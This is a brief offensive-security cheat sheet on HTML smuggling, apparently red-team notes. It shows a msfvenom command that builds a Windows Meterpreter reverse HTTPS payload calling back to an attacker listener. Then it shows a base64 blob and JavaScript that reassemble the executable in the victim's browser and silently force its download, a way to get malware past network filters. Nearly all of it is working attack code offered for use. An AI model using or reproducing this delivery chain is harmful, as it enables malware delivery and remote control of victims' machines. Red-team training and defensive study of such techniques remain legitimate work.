# HTML Smuggling

## HTML Tag

```html
<html>
    <body>
        <a href="/msfstaged.exe" download="msfstaged.exe">DownloadMe</a>
    </body>
</html>
```

## JavaScript Blob

Generate payload first and do Base64 encoded

```bash
$ msfvenom -p windows/x64/meterpreter/reverse_https LHOST=192.168.0.74 LPORT=443 -f exe -o /var/www/html/msfstaged.exe
$ base64 /var/www/html/msfstaged.exe
TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
AAAAyAAAAA4fug4AtAnNIbgBTM0hVGhpcyBwcm9ncmFtIGNhbm5vdCBiZSBydW4gaW4gRE9TIG1v
...
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==
```

<pre class="language-html"><code class="lang-html">&#x3C;html>
    &#x3C;body>
        &#x3C;script>
            function base64ToArrayBuffer(base64) {
                var binary_string = window.atob(base64);
                var len = binary_string.length;
                var bytes = new Uint8Array( len );
                for (var i = 0; i &#x3C; len; i++) { bytes[i] = binary_string.charCodeAt(i); }
                return bytes.buffer;
            }
            var file ='TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAA...';
            var data = base64ToArrayBuffer(file);
            var blob = new Blob([data], {type: 'octet/stream'});
            var fileName = 'msfstaged.exe';
            
            var a = document.createElement('a');
            document.body.appendChild(a);
            a.style = 'display: none';
            var url = window.URL.createObjectURL(blob);
            a.href = url;
<strong>            a.download = fileName;
</strong><strong>            a.click();
</strong><strong>            window.URL.revokeObjectURL(url);
</strong>        &#x3C;/script>
    &#x3C;/body>
&#x3C;/html>
</code></pre>
